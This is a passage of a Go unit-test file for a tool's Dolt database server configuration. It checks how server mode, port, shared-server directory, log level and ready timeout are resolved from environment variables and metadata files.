		t.Fatalf("SharedDoltDir: %v", err)
	}
	expected := filepath.Join(tmp, "dolt")
	if dir != expected {
		t.Errorf("SharedDoltDir = %q, want %q", dir, expected)
	}
}

func TestResolveServerDir_PerProject(t *testing.T) {
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
	config.ResetForTesting()
	result := resolveServerDir("/some/project/.beads")
	if result != "/some/project/.beads" {
		t.Errorf("expected per-project dir, got %s", result)
	}
}

func TestResolveServerDir_SharedMode(t *testing.T) {
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "1")
	result := resolveServerDir("/some/project/.beads")
	home, _ := os.UserHomeDir()
	expected := filepath.Join(home, ".beads", "shared-server")
	if result != expected {
		t.Errorf("resolveServerDir with shared mode = %q, want %q", result, expected)
	}
}

func TestDefaultConfig_SharedModeFixedPort(t *testing.T) {
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "1")
	t.Setenv("BEADS_DOLT_SERVER_PORT", "")
	dir := t.TempDir()
	cfg := DefaultConfig(dir)
	if cfg.Port != DefaultSharedServerPort {
		t.Errorf("shared mode: expected port %d (DefaultSharedServerPort), got %d", DefaultSharedServerPort, cfg.Port)
	}
}
func TestIsSharedServerModeForDirPrecedence(t *testing.T) {
	writeMode := func(t *testing.T, value string) string {
		t.Helper()
		beadsDir := filepath.Join(t.TempDir(), ".beads")
		if err := os.MkdirAll(beadsDir, 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(beadsDir, "config.yaml"),
			[]byte("dolt:\n  shared-server: "+value+"\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		return beadsDir
	}

	t.Run("environment overrides target", func(t *testing.T) {
		t.Setenv("BEADS_DOLT_SHARED_SERVER", "1")
		if !IsSharedServerModeForDir(writeMode(t, "false")) {
			t.Fatal("BEADS_DOLT_SHARED_SERVER=1 must override target shared-server=false")
		}
	})

	t.Run("target overrides active workspace", func(t *testing.T) {
		t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
		// An inherited port env var makes any target external via check 2c,
		// independent of its shared-server classification.
		t.Setenv("BEADS_DOLT_SERVER_PORT", "")
		t.Setenv("BEADS_DOLT_PORT", "")
		activeDir := writeMode(t, "true")
		targetDir := writeMode(t, "false")
		t.Setenv("BEADS_DIR", activeDir)
		config.ResetForTesting()
		t.Cleanup(config.ResetForTesting)
		if err := config.Initialize(); err != nil {
			t.Fatal(err)
		}
		if IsSharedServerModeForDir(targetDir) {
			t.Fatal("explicit target shared-server=false must override active workspace true")
		}
		if got := DefaultConfigForMode(targetDir, false).Mode; got != ServerModeOwned {
			t.Fatalf("explicit non-shared target mode = %s, want owned despite active shared workspace", got)
		}
	})

	t.Run("target true overrides active workspace", func(t *testing.T) {
		t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
		activeDir := writeMode(t, "false")
		targetDir := writeMode(t, "true")
		t.Setenv("BEADS_DIR", activeDir)
		config.ResetForTesting()
		t.Cleanup(config.ResetForTesting)
		if err := config.Initialize(); err != nil {
			t.Fatal(err)
		}
		if !IsSharedServerModeForDir(targetDir) {
			t.Fatal("explicit target shared-server=true must override active workspace false")
		}
		if got := DefaultConfigForMode(targetDir, true).Mode; got != ServerModeExternal {
			t.Fatalf("explicit shared target mode = %s, want external despite active non-shared workspace", got)
		}
	})
}

func TestDefaultConfig_SharedRemotesAPIPortIsMachineGlobal(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("USERPROFILE", home)
	t.Setenv("BEADS_SHARED_SERVER_DIR", filepath.Join(home, ".beads", "shared-server"))
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "1")
	t.Setenv("BEADS_DOLT_REMOTESAPI_PORT", "")

	projectBeads := filepath.Join(t.TempDir(), ".beads")
	if err := os.MkdirAll(projectBeads, 0o755); err != nil {
		t.Fatal(err)
	}
	projectCfg := configfile.DefaultConfig()
	projectCfg.DoltRemotesAPIPort = 7001
	if err := projectCfg.Save(projectBeads); err != nil {
		t.Fatal(err)
	}
	if got := DefaultConfig(projectBeads).RemotesAPIPort; got != 0 {
		t.Fatalf("shared remotesapi port = %d with no user-global value, want disabled 0 despite project metadata 7001", got)
	}

	if err := config.SetUserYamlConfig(remotesAPIPortConfigKey, "8001"); err != nil {
		t.Fatal(err)
	}
	configPath, err := config.UserConfigYamlPath()
	if err != nil {
		t.Fatal(err)
	}
	configBody, err := os.ReadFile(configPath)
	if err != nil {
		t.Fatal(err)
	}
	if got := config.GetUserYamlConfig(remotesAPIPortConfigKey); got != "8001" {
		t.Fatalf("user-global config %s contains %q but resolved remotesapi port = %q, want 8001", configPath, configBody, got)
	}

	if got := DefaultConfig(projectBeads).RemotesAPIPort; got != 8001 {
		t.Fatalf("shared remotesapi port = %d, want user-global 8001 (project metadata must not skew one shared process)", got)
	}
	t.Setenv("BEADS_DOLT_REMOTESAPI_PORT", "not-a-port")
	if got := DefaultConfig(projectBeads).RemotesAPIPort; got != 8001 {
		t.Fatalf("malformed env resolved remotesapi port = %d, want persisted 8001", got)
	}

	t.Setenv("BEADS_DOLT_REMOTESAPI_PORT", "9001")
	if got := DefaultConfig(projectBeads).RemotesAPIPort; got != 9001 {
		t.Fatalf("shared remotesapi port = %d, want env override 9001", got)
	}

	t.Setenv("BEADS_DOLT_REMOTESAPI_PORT", "0")
	if got := DefaultConfig(projectBeads).RemotesAPIPort; got != 0 {
		t.Fatalf("shared remotesapi port = %d, want explicit env disable 0", got)
	}
	t.Setenv("BEADS_DOLT_REMOTESAPI_PORT", "")
	if err := config.SetUserYamlConfig(remotesAPIPortConfigKey, "0"); err != nil {
		t.Fatal(err)
	}
	if got := DefaultConfig(projectBeads).RemotesAPIPort; got != 0 {
		t.Fatalf("persisted shared remotesapi port = %d, want explicit disable 0", got)
	}
}

func TestDefaultConfig_RemotesAPIPortDisabledByDefault(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("USERPROFILE", home)
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
	t.Setenv("BEADS_DOLT_REMOTESAPI_PORT", "")

	beadsDir := filepath.Join(t.TempDir(), ".beads")
	if err := os.MkdirAll(beadsDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if got := DefaultConfig(beadsDir).RemotesAPIPort; got != 0 {
		t.Fatalf("unconfigured remotesapi port = %d, want disabled 0", got)
	}
}

func TestDefaultConfig_SharedModeGeneralPortOverrides(t *testing.T) {
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "1")
	t.Setenv("BEADS_DOLT_SERVER_PORT", "5000")
	t.Setenv("GT_ROOT", "")
	dir := t.TempDir()
	cfg := DefaultConfig(dir)
	if cfg.Port != 5000 {
		t.Errorf("BEADS_DOLT_SERVER_PORT should override shared mode default, got %d", cfg.Port)
	}
}

func TestDefaultSharedServerPort_DiffersFromDefault(t *testing.T) {
	if DefaultSharedServerPort == configfile.DefaultDoltServerPort {
		t.Errorf("DefaultSharedServerPort (%d) must differ from DefaultDoltServerPort (%d) to avoid orchestrator conflict",
			DefaultSharedServerPort, configfile.DefaultDoltServerPort)
	}
}

func TestDefaultConfig_SharedModeBeadsDir(t *testing.T) {
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "1")
	t.Setenv("BEADS_DOLT_SERVER_PORT", "")
	cfg := DefaultConfig("/some/project/.beads")
	home, _ := os.UserHomeDir()
	expected := filepath.Join(home, ".beads", "shared-server")
	if cfg.BeadsDir != expected {
		t.Errorf("DefaultConfig.BeadsDir = %q, want %q", cfg.BeadsDir, expected)
	}
}

// --- ServerMode tests ---

func TestResolveServerMode_Default(t *testing.T) {
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
	t.Setenv("BEADS_DOLT_SERVER_MODE", "")
	t.Setenv("BEADS_DOLT_SERVER_PORT", "")
	t.Setenv("BEADS_DOLT_PORT", "")
	config.ResetForTesting()

	dir := t.TempDir()
	mode := ResolveServerMode(dir)
	if mode != ServerModeOwned {
		t.Errorf("expected ServerModeOwned for empty dir, got %v", mode)
	}
}

func TestResolveServerMode_SharedServer(t *testing.T) {
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "1")
	t.Setenv("BEADS_DOLT_SERVER_MODE", "")

	dir := t.TempDir()
	mode := ResolveServerMode(dir)
	if mode != ServerModeExternal {
		t.Errorf("expected ServerModeExternal with shared server, got %v", mode)
	}
}

func TestResolveServerMode_ExplicitPort(t *testing.T) {
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
	t.Setenv("BEADS_DOLT_SERVER_MODE", "")
	config.ResetForTesting()

	dir := t.TempDir()
	// Write metadata.json with explicit port
	metaCfg := &configfile.Config{
		DoltServerPort: 3307,
	}
	if err := metaCfg.Save(dir); err != nil {
		t.Fatal(err)
	}

	mode := ResolveServerMode(dir)
	if mode != ServerModeExternal {
		t.Errorf("expected ServerModeExternal with explicit port, got %v", mode)
	}
}

func TestResolveServerMode_HostInferredExternal(t *testing.T) {
	// GH#3545: a non-localhost host with no explicit mode or port means
	// the server lives on another machine — bd cannot own its lifecycle,
	// so "bd dolt start" must not launch a repo-local server against it.
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
	t.Setenv("BEADS_DOLT_SERVER_MODE", "")
	t.Setenv("BEADS_DOLT_SERVER_HOST", "")
	// Same ambient-inheritance fix as TestResolveServerMode_EnvHostBeatsEmbeddedMetadata:
	// this asserts the host-only DEFAULT port, so an inherited
	// BEADS_DOLT_SERVER_PORT silently becomes the expected value's competitor.
	// Pre-dates check 2c -- it fails on origin/main too, on any host that
	// exports one.
	t.Setenv("BEADS_DOLT_SERVER_PORT", "")
	t.Setenv("BEADS_DOLT_PORT", "")
	config.ResetForTesting()

	dir := t.TempDir()
	metaCfg := &configfile.Config{
		DoltServerHost: "10.0.0.5",
	}
	if err := metaCfg.Save(dir); err != nil {
		t.Fatal(err)
	}

	mode := ResolveServerMode(dir)
	if mode != ServerModeExternal {
		t.Errorf("expected ServerModeExternal with non-localhost host, got %v", mode)
	}

	// Host-only config must fall back to the documented default port,
	// not 0 — there is no local Start() to allocate one for a remote
	// server (cross-vendor review P1, 2026-08-02).
	cfg := DefaultConfig(dir)
	if cfg.Port != configfile.DefaultDoltServerPort {
		t.Errorf("DefaultConfig.Port = %d, want %d for host-only external config", cfg.Port, configfile.DefaultDoltServerPort)
	}
	if cfg.PortSource != PortSourceExternalHostDefault {
		t.Errorf("DefaultConfig.PortSource = %q, want %q", cfg.PortSource, PortSourceExternalHostDefault)
	}

	// A stale local port file (bd's bookkeeping for a bd-owned LOCAL
	// server) must not be paired with the remote host (cross-vendor
	// review round 4): still expect the documented default.
	if err := os.WriteFile(portPath(dir), []byte("45123"), 0600); err != nil {
		t.Fatal(err)
	}
	cfg = DefaultConfig(dir)
	if cfg.Port != configfile.DefaultDoltServerPort {
		t.Errorf("DefaultConfig.Port = %d, want %d: stale local port file must be ignored for a remote host", cfg.Port, configfile.DefaultDoltServerPort)
	}
	if err := os.Remove(portPath(dir)); err != nil {
		t.Fatal(err)
	}

	// Localhost host stays owned.
	metaCfg = &configfile.Config{
		DoltServerHost: "127.0.0.1",
	}
	if err := metaCfg.Save(dir); err != nil {
		t.Fatal(err)
	}
	if mode := ResolveServerMode(dir); mode != ServerModeOwned {
		t.Errorf("expected ServerModeOwned with localhost host, got %v", mode)
	}
}

func TestResolveServerMode_EnvHostBeatsEmbeddedMetadata(t *testing.T) {
	// GH#2949 precedent applied to the host env var: a runtime remote
	// host must beat stale dolt_mode=embedded metadata, and the two mode
	// resolvers (IsDoltServerMode, ResolveServerMode) must agree — or
	// data commands select SQL-server storage while lifecycle/port
	// resolution runs embedded (cross-vendor review round 4).
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
	t.Setenv("BEADS_DOLT_SERVER_MODE", "")
	t.Setenv("BEADS_DOLT_SERVER_HOST", "192.0.2.10")
	// This test is about HOST inference; the port env vars are a different
	// input and must be neutralized rather than inherited. Without these two
	// lines the test reads whatever the developer's shell exports: on a rig
	// with BEADS_DOLT_SERVER_PORT set it failed at the DefaultConfig.Port
	// assertion below (that failure predates the port-env work and reproduces
	// on origin/main) and, once check 2c existed, at the proxied-server and
	// localhost-override assertions too.
	t.Setenv("BEADS_DOLT_SERVER_PORT", "")
	t.Setenv("BEADS_DOLT_PORT", "")
	config.ResetForTesting()

	dir := t.TempDir()
	metaCfg := &configfile.Config{
		DoltMode: configfile.DoltModeEmbedded,
	}
	if err := metaCfg.Save(dir); err != nil {
		t.Fatal(err)
	}

	if mode := ResolveServerMode(dir); mode != ServerModeExternal {
		t.Errorf("expected ServerModeExternal with remote env host over embedded metadata, got %v", mode)
	}
	cfg := DefaultConfig(dir)
	if cfg.Port != configfile.DefaultDoltServerPort {
		t.Errorf("DefaultConfig.Port = %d, want %d", cfg.Port, configfile.DefaultDoltServerPort)
	}

	// Proxied-server workspaces are exempt, matching the inference gate.
	metaCfg = &configfile.Config{
		DoltMode: configfile.DoltModeProxiedServer,
	}
	if err := metaCfg.Save(dir); err != nil {
		t.Fatal(err)
	}
	if mode := ResolveServerMode(dir); mode == ServerModeExternal {
		t.Errorf("proxied-server workspace must not be reclassified external by env host; got %v", mode)
	}
	// Same exemption, the other inference input: an ambient server port must
	// not reclassify a proxied workspace either. Check 2c originally lacked
	// this guard, so a proxied constellation with BEADS_DOLT_SERVER_PORT set
	// -- ours -- resolved external.
	func() {
		t.Setenv("BEADS_DOLT_SERVER_PORT", "3308")
		defer t.Setenv("BEADS_DOLT_SERVER_PORT", "")
		if mode := ResolveServerMode(dir); mode == ServerModeExternal {
			t.Errorf("proxied-server workspace must not be reclassified external by an ambient server port; got %v", mode)
		}
	}()

	// An EMPTY env host behaves as unset (matching GetDoltServerHost,
	// cross-vendor review round 6): the remote metadata host stays
	// effective, so inference still fires. Suppression requires an
	// explicit localhost value.
	t.Setenv("BEADS_DOLT_SERVER_HOST", "")
	metaCfg = &configfile.Config{
		DoltServerHost: "10.0.0.5",
	}
	if err := metaCfg.Save(dir); err != nil {
		t.Fatal(err)
	}
	if mode := ResolveServerMode(dir); mode != ServerModeExternal {
		t.Errorf("expected ServerModeExternal: empty env host must not mask the effective remote metadata host, got %v", mode)
	}
	t.Setenv("BEADS_DOLT_SERVER_HOST", "localhost")
	if mode := ResolveServerMode(dir); mode != ServerModeOwned {
		t.Errorf("expected ServerModeOwned with explicit localhost env override, got %v", mode)
	}
}

func TestResolveServerMode_ServerModeEnv(t *testing.T) {
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
	t.Setenv("BEADS_DOLT_SERVER_MODE", "1")
	config.ResetForTesting()

	dir := t.TempDir()
	mode := ResolveServerMode(dir)
	if mode != ServerModeExternal {
		t.Errorf("expected ServerModeExternal with BEADS_DOLT_SERVER_MODE=1, got %v", mode)
	}
}

func TestResolveServerMode_EmbeddedMode(t *testing.T) {
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
	t.Setenv("BEADS_DOLT_SERVER_MODE", "")
	t.Setenv("BEADS_DOLT_SERVER_PORT", "")
	t.Setenv("BEADS_DOLT_PORT", "")
	config.ResetForTesting()

	dir := t.TempDir()
	// Write metadata.json with embedded mode
	metaCfg := &configfile.Config{
		DoltMode: "embedded",
	}
	if err := metaCfg.Save(dir); err != nil {
		t.Fatal(err)
	}

	mode := ResolveServerMode(dir)
	if mode != ServerModeEmbedded {
		t.Errorf("expected ServerModeEmbedded with dolt_mode=embedded, got %v", mode)
	}
}

func TestResolveServerMode_EnvPortImpliesExternal(t *testing.T) {
	// A port arriving via env var (BEADS_DOLT_SERVER_PORT or the legacy
	// BEADS_DOLT_PORT) is the orchestrator's signal that the server address
	// is externally managed — GetDoltServerPort() already treats both as
	// first-class port signals ("orchestrator sets this"). ResolveServerMode
	// must agree, or a deployment whose port arrives via env var resolves
	// owned even though bd never launched the server and ensureDoltInit
	// never ran for it (be-9i0yq.1).
	tests := []struct {
		name   string
		envVar string
	}{
		{"BEADS_DOLT_SERVER_PORT", "BEADS_DOLT_SERVER_PORT"},
		{"BEADS_DOLT_PORT", "BEADS_DOLT_PORT"},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
			t.Setenv("BEADS_DOLT_SERVER_MODE", "")
			t.Setenv("BEADS_DOLT_SERVER_PORT", "")
			t.Setenv("BEADS_DOLT_PORT", "")
			t.Setenv(tc.envVar, "13307")
			config.ResetForTesting()

			dir := t.TempDir()
			mode := ResolveServerMode(dir)
			if mode != ServerModeExternal {
				t.Errorf("expected ServerModeExternal with %s set and no metadata.json, got %v", tc.envVar, mode)
			}
		})
	}
}

// TestDialConfig_LegacyPortEnv pins DialConfig's handling of the legacy
// BEADS_DOLT_PORT, which the store dials but portSources does not read: it
// replaces a missing or port-file port (the store's applyConfigDefaults rule),
// so the diagnostics do not dial (and advise about) port 0 or a leftover
// port-file port, and it leaves an authoritative metadata.json port alone. It
// is parsed untrimmed, as applyConfigDefaults parses it, so a padded value the
// store does not dial is not dialed here either.
func TestDialConfig_LegacyPortEnv(t *testing.T) {
	for _, tc := range []struct {
		name         string
		serverPort   string
		legacyPort   string
		portFile     int
		metadataPort int
		wantPort     int
		wantSource   PortSource
	}{
		{name: "neither", wantSource: PortSourceUnset},
		{name: "legacy only", legacyPort: "13307", wantPort: 13307, wantSource: PortSourceEnv},
		{name: "BEADS_DOLT_SERVER_PORT wins", serverPort: "13400", legacyPort: "13307", wantPort: 13400, wantSource: PortSourceEnv},
		{name: "legacy invalid", legacyPort: "not-a-port", wantSource: PortSourceUnset},
		{name: "legacy padded", legacyPort: " 13307\n", wantSource: PortSourceUnset},
		{name: "legacy padded beside a port file", legacyPort: " 13307\n", portFile: 14444, wantPort: 14444, wantSource: PortSourcePortFile},
		{name: "legacy over port file", legacyPort: "13307", portFile: 14444, wantPort: 13307, wantSource: PortSourceEnv},
		{name: "port file without legacy", portFile: 14444, wantPort: 14444, wantSource: PortSourcePortFile},
		{name: "metadata over legacy", legacyPort: "13307", metadataPort: 15555, wantPort: 15555, wantSource: PortSourceMetadataJSON},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
			t.Setenv("BEADS_DOLT_SERVER_MODE", "")
			t.Setenv("BEADS_DOLT_SERVER_PORT", tc.serverPort)
			t.Setenv("BEADS_DOLT_PORT", tc.legacyPort)
			config.ResetForTesting()

			beadsDir := t.TempDir()
			if tc.portFile > 0 {
				if err := writePortFile(beadsDir, tc.portFile); err != nil {
					t.Fatal(err)
				}
			}
			if tc.metadataPort > 0 {
				meta := fmt.Sprintf(`{"backend":"dolt","dolt_mode":"server","dolt_server_port":%d}`, tc.metadataPort)
				if err := os.WriteFile(filepath.Join(beadsDir, "metadata.json"), []byte(meta), 0o600); err != nil {
					t.Fatal(err)
				}
			}
			cfg := DialConfig(beadsDir)
			if cfg.Port != tc.wantPort || cfg.PortSource != tc.wantSource {
				t.Errorf("DialConfig = port %d source %v, want port %d source %v",
					cfg.Port, cfg.PortSource, tc.wantPort, tc.wantSource)
			}
		})
	}
}

func TestServerMode_String(t *testing.T) {
	tests := []struct {
		mode ServerMode
		want string
	}{
		{ServerModeOwned, "owned"},
		{ServerModeExternal, "external"},
		{ServerModeEmbedded, "embedded"},
		{ServerMode(99), "ServerMode(99)"},
	}
	for _, tc := range tests {
		if got := tc.mode.String(); got != tc.want {
			t.Errorf("ServerMode(%d).String() = %q, want %q", int(tc.mode), got, tc.want)
		}
	}
}

func TestDefaultConfig_IncludesMode(t *testing.T) {
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
	t.Setenv("BEADS_DOLT_SERVER_MODE", "")
	t.Setenv("BEADS_DOLT_SERVER_PORT", "")
	config.ResetForTesting()

	dir := t.TempDir()
	cfg := DefaultConfig(dir)
	if cfg.Mode != ServerModeOwned {
		t.Errorf("expected DefaultConfig.Mode = Owned for empty dir, got %v", cfg.Mode)
	}
}

// --- Upgrade regression tests (GH#2949) ---
// Verify that runtime env vars override stale metadata.json dolt_mode=embedded
// so that upgrades don't silently switch repos into embedded mode.

func TestResolveServerMode_SharedServerOverridesStaleEmbedded(t *testing.T) {
	// Simulate the GH#2949 bug: metadata.json has dolt_mode=embedded but
	// the user has BEADS_DOLT_SHARED_SERVER enabled. Before the fix,
	// ResolveServerMode returned ServerModeEmbedded; after, ServerModeExternal.
	dir := t.TempDir()
	beadsDir := filepath.Join(dir, ".beads")
	if err := os.MkdirAll(beadsDir, 0750); err != nil {
		t.Fatal(err)
	}
	cfg := &configfile.Config{
		Database: "dolt",
		Backend:  "dolt",
		DoltMode: configfile.DoltModeEmbedded,
	}
	if err := cfg.Save(beadsDir); err != nil {
		t.Fatal(err)
	}

	t.Setenv("BEADS_DOLT_SHARED_SERVER", "1")
	t.Setenv("BEADS_DOLT_SERVER_MODE", "")
	config.ResetForTesting()

	got := ResolveServerMode(beadsDir)
	if got != ServerModeExternal {
		t.Errorf("ResolveServerMode with shared-server + stale embedded = %v, want ServerModeExternal", got)
	}
}

func TestResolveServerMode_ServerModeEnvOverridesStaleEmbedded(t *testing.T) {
	dir := t.TempDir()
	beadsDir := filepath.Join(dir, ".beads")
	if err := os.MkdirAll(beadsDir, 0750); err != nil {
		t.Fatal(err)
	}
	cfg := &configfile.Config{
		Database: "dolt",
		Backend:  "dolt",
		DoltMode: configfile.DoltModeEmbedded,
	}
	if err := cfg.Save(beadsDir); err != nil {
		t.Fatal(err)
	}

	t.Setenv("BEADS_DOLT_SERVER_MODE", "1")
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
	config.ResetForTesting()

	got := ResolveServerMode(beadsDir)
	if got != ServerModeExternal {
		t.Errorf("ResolveServerMode with SERVER_MODE=1 + stale embedded = %v, want ServerModeExternal", got)
	}
}

func TestResolveServerMode_EmbeddedHonoredWithoutServerEnv(t *testing.T) {
	// When no server env vars are set, metadata.json embedded mode is correct.
	dir := t.TempDir()
	beadsDir := filepath.Join(dir, ".beads")
	if err := os.MkdirAll(beadsDir, 0750); err != nil {
		t.Fatal(err)
	}
	cfg := &configfile.Config{
		Database: "dolt",
		Backend:  "dolt",
		DoltMode: configfile.DoltModeEmbedded,
	}
	if err := cfg.Save(beadsDir); err != nil {
		t.Fatal(err)
	}

	t.Setenv("BEADS_DOLT_SERVER_MODE", "")
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
	t.Setenv("BEADS_DOLT_SERVER_PORT", "")
	t.Setenv("BEADS_DOLT_PORT", "")
	config.ResetForTesting()

	got := ResolveServerMode(beadsDir)
	if got != ServerModeEmbedded {
		t.Errorf("ResolveServerMode with no server env = %v, want ServerModeEmbedded", got)
	}
}

func TestResolveServerMode_EnvPortOverridesStaleEmbedded(t *testing.T) {
	// GH#2949 precedent applied to the port env var: a runtime
	// BEADS_DOLT_SERVER_PORT/BEADS_DOLT_PORT must beat stale
	// dolt_mode=embedded metadata, same as the shared-server, explicit
	// server-mode, and host env vars above (be-9i0yq.1).
	dir := t.TempDir()
	beadsDir := filepath.Join(dir, ".beads")
	if err := os.MkdirAll(beadsDir, 0750); err != nil {
		t.Fatal(err)
	}
	cfg := &configfile.Config{
		Database: "dolt",
		Backend:  "dolt",
		DoltMode: configfile.DoltModeEmbedded,
	}
	if err := cfg.Save(beadsDir); err != nil {
		t.Fatal(err)
	}

	t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
	t.Setenv("BEADS_DOLT_SERVER_MODE", "")
	t.Setenv("BEADS_DOLT_SERVER_PORT", "13307")
	t.Setenv("BEADS_DOLT_PORT", "")
	config.ResetForTesting()

	got := ResolveServerMode(beadsDir)
	if got != ServerModeExternal {
		t.Errorf("ResolveServerMode with env port + stale embedded = %v, want ServerModeExternal", got)
	}
}

func TestReadyTimeout(t *testing.T) {
	tests := []struct {
		name     string
		envValue string
		setEnv   bool
		want     time.Duration
	}{
		{"unset defaults to 10s", "", false, 10 * time.Second},
		{"empty string defaults to 10s", "", true, 10 * time.Second},
		{"valid integer seconds", "120", true, 120 * time.Second},
		{"whitespace is trimmed", "  60  ", true, 60 * time.Second},
		{"invalid string falls back", "notanumber", true, 10 * time.Second},
		{"zero falls back", "0", true, 10 * time.Second},
		{"negative falls back", "-5", true, 10 * time.Second},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if tt.setEnv {
				t.Setenv("BEADS_DOLT_READY_TIMEOUT", tt.envValue)
			} else {
				// Save and restore any pre-existing value so we don't
				// leak env state into subsequent tests.
				if prev, ok := os.LookupEnv("BEADS_DOLT_READY_TIMEOUT"); ok {
					t.Cleanup(func() { os.Setenv("BEADS_DOLT_READY_TIMEOUT", prev) })
				}
				os.Unsetenv("BEADS_DOLT_READY_TIMEOUT")
			}
			got := readyTimeout()
			if got != tt.want {
				t.Errorf("readyTimeout() = %v, want %v", got, tt.want)
			}
		})
	}
}

// TestBuildDoltServerArgs verifies the argv constructed for `dolt sql-server`
// includes the platform-appropriate --loglevel and expected host/port. This
// pins the fix for the field report where dolt-server.log ballooned to
// hundreds of MB with `msg=NewConnection` / `msg=ConnectionClosed` spam
// because dolt logs connection open/close at INFO by default.
//
// Platforms that cannot verify listener ownership use info so startup can
// require Dolt's ready line; checked platforms retain the warning floor.
func TestBuildDoltServerArgs(t *testing.T) {
	tests := []struct {
		name     string
		host     string
		port     int
		wantHost string
		wantPort string
	}{
		{
			name:     "loopback ipv4 with ephemeral-style port",
			host:     "127.0.0.1",
			port:     54321,
			wantHost: "127.0.0.1",
			wantPort: "54321",
		},
		{
			name:     "localhost hostname with default dolt port",
			host:     "localhost",
			port:     3306,
			wantHost: "localhost",
			wantPort: "3306",
		},
		{
			name:     "ipv6 loopback with low port",
			host:     "::1",
			port:     1024,
			wantHost: "::1",
			wantPort: "1024",
		},
	}

	// Levels that MUST NOT appear — except info where startup needs Dolt's
	// ready line because listener ownership cannot be checked.
	forbiddenLevels := []string{"trace", "debug"}
	if listenerOwnershipChecked {
		forbiddenLevels = append(forbiddenLevels, "info")
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			args := buildDoltServerArgs(tc.host, tc.port, 0, false, "")

			if len(args) == 0 || args[0] != "sql-server" {
				t.Fatalf("args[0] = %q, want %q; full args: %v",
					firstOrEmpty(args), "sql-server", args)
			}

			// -H <host>
			hostIdx := indexOf(args, "-H")
			if hostIdx < 0 || hostIdx+1 >= len(args) {
				t.Fatalf("missing -H <host> in args: %v", args)
			}
			if got := args[hostIdx+1]; got != tc.wantHost {
				t.Errorf("host = %q, want %q", got, tc.wantHost)
			}

			// -P <port>
			portIdx := indexOf(args, "-P")
			if portIdx < 0 || portIdx+1 >= len(args) {
				t.Fatalf("missing -P <port> in args: %v", args)
			}
			if got := args[portIdx+1]; got != tc.wantPort {
				t.Errorf("port = %q, want %q", got, tc.wantPort)
			}
			if indexOf(args, "--remotesapi-port") >= 0 {
				t.Errorf("disabled remotesapi must not add a flag: %v", args)
			}

			// --loglevel=<level> — the actual fix.
			logLevel, ok := findLogLevel(args)
			if !ok {
				t.Fatalf("missing --loglevel flag in args; got: %v", args)
			}
			for _, bad := range forbiddenLevels {
				if logLevel == bad {
					t.Errorf("--loglevel=%s is too verbose; "+
						"dolt logs NewConnection/ConnectionClosed at INFO, "+
						"which caused the ~380MB dolt-server.log field report. "+
						"Use warning/error/fatal instead.", logLevel)
				}
			}
			// Sanity-check we're using a level dolt actually accepts.
			validLevels := map[string]bool{
				"trace": true, "debug": true, "info": true,
				"warning": true, "error": true, "fatal": true,
			}
			if !validLevels[logLevel] {
				t.Errorf("--loglevel=%s is not a valid dolt log level "+
					"(valid: trace, debug, info, warning, error, fatal)",
					logLevel)
			}
		})
	}
}

// TestBuildDoltServerArgs_DebugMode verifies argv shape when debug mode
// is enabled. The top-level dolt flags (--prof, --prof-path) MUST come
// before the sql-server subcommand — dolt's argv scanner terminates on
// the first unknown token (see ~/cursor_src/dolt/go/cmd/dolt/dolt.go
// runMain). Placing --prof after sql-server silently drops profiling.
func TestBuildDoltServerArgs_DebugMode(t *testing.T) {
	const profDir = "/tmp/test-pprof"
	args := buildDoltServerArgs("127.0.0.1", 3308, 0, true, profDir)

	// --prof and --prof-path must precede sql-server.
	subIdx := indexOf(args, "sql-server")
	if subIdx < 0 {
		t.Fatalf("missing sql-server in args: %v", args)
	}

	profIdx := indexOf(args, "--prof")
	if profIdx < 0 {
		t.Fatalf("missing --prof in debug args: %v", args)
	}
	if profIdx >= subIdx {
		t.Errorf("--prof at idx %d must precede sql-server at idx %d (dolt argv scanner stops at unknown tokens); got: %v",
			profIdx, subIdx, args)
	}
	if got := args[profIdx+1]; got != "cpu" {
		t.Errorf("--prof value = %q, want %q", got, "cpu")
	}

	pathIdx := indexOf(args, "--prof-path")
	if pathIdx < 0 {
		t.Fatalf("missing --prof-path in debug args: %v", args)
	}
	if pathIdx >= subIdx {
		t.Errorf("--prof-path at idx %d must precede sql-server at idx %d; got: %v",
			pathIdx, subIdx, args)
	}
	if got := args[pathIdx+1]; got != profDir {
		t.Errorf("--prof-path value = %q, want %q", got, profDir)
	}

	// Debug forces --loglevel=debug, overriding the normal warning floor.
	logLevel, ok := findLogLevel(args)
	if !ok {
		t.Fatalf("missing --loglevel in debug args: %v", args)
	}
	if logLevel != "debug" {
		t.Errorf("debug mode --loglevel = %q, want %q", logLevel, "debug")
	}
}

// TestBuildDoltServerArgs_NoDebugFlagsWhenDisabled guards against a
// regression where debug-only argv leaks into a non-debug invocation.
// The warning loglevel floor is also reasserted here so a future
// refactor can't silently degrade only the non-debug path.
func TestBuildDoltServerArgs_NoDebugFlagsWhenDisabled(t *testing.T) {
